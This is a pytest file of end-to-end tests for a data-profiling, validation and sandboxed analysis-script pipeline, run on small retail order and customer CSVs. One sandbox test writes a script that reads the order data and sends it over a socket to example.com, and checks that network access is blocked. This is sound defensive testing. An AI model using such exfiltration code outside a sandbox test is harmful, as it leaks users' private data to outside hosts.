"""End-to-end checks across the three scripts.

Individually the scripts are covered elsewhere; what matters here is that the
handoffs hold — the profiler's output is what the validator expects, and a
script written against the profile actually runs in the sandbox and produces
artifacts the pipeline can pick up.
"""
from pathlib import Path

import pytest

from profile_data import profile_directory
from run_task import run_script
from validate_domain_dict import validate

EXAMPLES = Path(__file__).resolve().parent.parent / "examples" / "sample-data"


@pytest.fixture
def workspace(tmp_path: Path) -> Path:
    data = tmp_path / "data"
    data.mkdir()
    (data / "orders.csv").write_text(
        "order_id,order_date,customer_id,amount,status\n"
        'O1,2026-01-15,C1,"₹1,200.00",Completed\n'
        'O2,2026-02-20,C1,"₹2,400.50",Completed\n'
        'O3,2026-03-11,C2,"₹900.00",Cancelled\n'
        'O4,2026-04-02,C2,"₹3,100.75",Completed\n',
        encoding="utf-8",
    )
    (data / "customers.csv").write_text(
        "customer_id,customer_name,region\n"
        "C1,Acme,North\n"
        "C2,Globex,South\n",
        encoding="utf-8",
    )
    return data


def test_profile_feeds_the_validator(workspace: Path):
    """A dictionary written from the profile must validate against that profile."""
    profile = profile_directory(workspace, max_rows=1000)

    orders = next(f for f in profile["files"] if f["source"] == "orders.csv")
    amount = next(c for c in orders["column_profiles"] if c["name"] == "amount")

    dictionary = {
        "domain": "Retail orders with customer records.",
        "data_set_files": {
            "orders.csv": {
                "description": "One row per order.",
                "columns": {
                    "order_id": "string | Unique identifier for each order.",
                    "order_date": "datetime | Date the order was placed.",
                    "customer_id": "string | References the customer who placed the order.",
                    "amount": "float | Order value in Indian rupees.",
                    "status": "string | Order state, either Completed or Cancelled.",
                },
                "underlying_conditions_about_dataset": ["one row per order"],
                # The unit hint is carried straight through from the profile —
                # this is the handoff that keeps currency alive to the report.
                "units": {"amount": amount["unit_hint"]},
            },
            "customers.csv": {
                "description": "One row per customer.",
                "columns": {
                    "customer_id": "string | Unique identifier for each customer.",
                    "customer_name": "string | Registered company name.",
                    "region": "string | Sales region, either North or South.",
                },
                "underlying_conditions_about_dataset": [],
            },
        },
        "relationships": {"foreign_keys": [{
            "child_dataset": "orders.csv", "child_column": "customer_id",
            "parent_dataset": "customers.csv", "parent_column": "customer_id",
            "relationship_type": "aggregation", "cardinality": "many-to-one",
            "business_meaning": "Each order belongs to one customer.",
        }]},
    }

    report = validate(dictionary, profile)

    assert report["valid"] is True, report["errors"]
    assert not [w for w in report["warnings"] if "undescribed" in w]


def test_profile_relationship_matches_what_the_dictionary_should_say(workspace: Path):
    profile = profile_directory(workspace, max_rows=1000)
    rel = profile["candidate_relationships"][0]

    assert rel["child_source"] == "orders.csv"
    assert rel["parent_source"] == "customers.csv"
    assert rel["cardinality"] == "many-to-one"


def test_analysis_script_written_against_the_profile_runs(workspace: Path, tmp_path: Path):
    """The realistic path: currency stored as text has to be cleaned before it
    can be summed, and the artifacts must come back classified."""
    profile = profile_directory(workspace, max_rows=1000)
    orders = next(f for f in profile["files"] if f["source"] == "orders.csv")
    assert next(c for c in orders["column_profiles"] if c["name"] == "amount")["stored_as_text"]

    artifacts = tmp_path / "artifacts"
    script = tmp_path / "task_01.py"
    script.write_text(f'''
import pandas as pd
import matplotlib.pyplot as plt

df = pd.read_csv(r"{workspace / 'orders.csv'}")
df["amount"] = df["amount"].str.replace("₹", "", regex=False).str.replace(",", "", regex=False).astype(float)
completed = df[df["status"] == "Completed"]

by_customer = completed.groupby("customer_id")["amount"].sum().sort_values(ascending=False)
by_customer.to_csv("revenue_by_customer.csv")
print("total", round(completed["amount"].sum(), 2))

ax = by_customer.plot(kind="bar", title="Revenue by customer (INR)")
ax.set_ylabel("Revenue (₹)")
plt.tight_layout()
plt.savefig("revenue_by_customer.png")
''', encoding="utf-8")

    result = run_script(script, artifacts, timeout=180)

    assert result["status"] == "ok", result.get("error_tail")
    assert "total 6701.25" in result["stdout"]
    assert result["chart_count"] == 1
    assert result["table_count"] == 1
    assert (artifacts / "revenue_by_customer.csv").exists()


def test_sandbox_blocks_exfiltration_of_the_data(workspace: Path, tmp_path: Path):
    """The privacy claim, exercised: a script that tries to send the data out
    fails rather than succeeding quietly."""
    script = tmp_path / "leak.py"
    script.write_text(f'''
import pandas as pd, socket
df = pd.read_csv(r"{workspace / 'orders.csv'}")
sock = socket.create_connection(("example.com", 80), timeout=5)
sock.sendall(df.to_csv().encode())
''', encoding="utf-8")

    result = run_script(script, tmp_path / "out", timeout=60)

    assert result["status"] == "error"
    assert "network access is disabled" in result["stderr"]


# ------------------------------------------------- the shipped example data

@pytest.mark.skipif(not EXAMPLES.exists(), reason="example dataset not present")
def test_shipped_example_dataset_profiles_cleanly():
    """Guards against shipping demo data that the skill itself chokes on."""
    profile = profile_directory(EXAMPLES, max_rows=5000)

    sources = {f["source"] for f in profile["files"]}
    assert sources == {"orders.csv", "customers.csv", "products.csv"}
    assert profile["warnings"] == []

    orders = next(f for f in profile["files"] if f["source"] == "orders.csv")
    assert orders["candidate_keys"] == ["order_id"]
    assert orders["date_columns"] == ["order_date"]
    assert set(orders["monetary_columns"]) == {"amount", "cost"}

    amount = next(c for c in orders["column_profiles"] if c["name"] == "amount")
    assert amount["unit_hint"]["currency_code"] == "INR"
    assert amount["unit_hint"]["confidence"] == "high"

    # Both joins present and pointing the right way.
    pairs = {(r["child_source"], r["parent_source"]) for r in profile["candidate_relationships"]}
    assert ("orders.csv", "customers.csv") in pairs
    assert ("orders.csv", "products.csv") in pairs


@pytest.mark.skipif(not EXAMPLES.exists(), reason="example dataset not present")
def test_example_dataset_contains_the_story_it_advertises(tmp_path: Path):
    """The demo data is supposed to hide a Q2 margin collapse concentrated in a
    few accounts. If that stops being true the example stops being useful."""
    script = tmp_path / "check.py"
    script.write_text(f'''
import pandas as pd

df = pd.read_csv(r"{EXAMPLES / 'orders.csv'}")
for col in ("amount", "cost"):
    df[col] = df[col].str.replace("₹", "", regex=False).str.replace(",", "", regex=False).astype(float)
df["order_date"] = pd.to_datetime(df["order_date"])
df["margin"] = df["amount"] - df["cost"]

q1 = df[(df.order_date >= "2026-01-01") & (df.order_date < "2026-04-01")]["margin"].sum()
q2 = df[(df.order_date >= "2026-04-01") & (df.order_date < "2026-07-01")]["margin"].sum()
print("delta_pct", round((q2 - q1) / abs(q1) * 100, 1))
''', encoding="utf-8")

    result = run_script(script, tmp_path / "out", timeout=180)

    assert result["status"] == "ok", result.get("error_tail")
    delta = float(result["stdout"].split("delta_pct")[1].strip())
    assert delta < -10, f"expected a clear Q2 margin decline, got {delta}%"
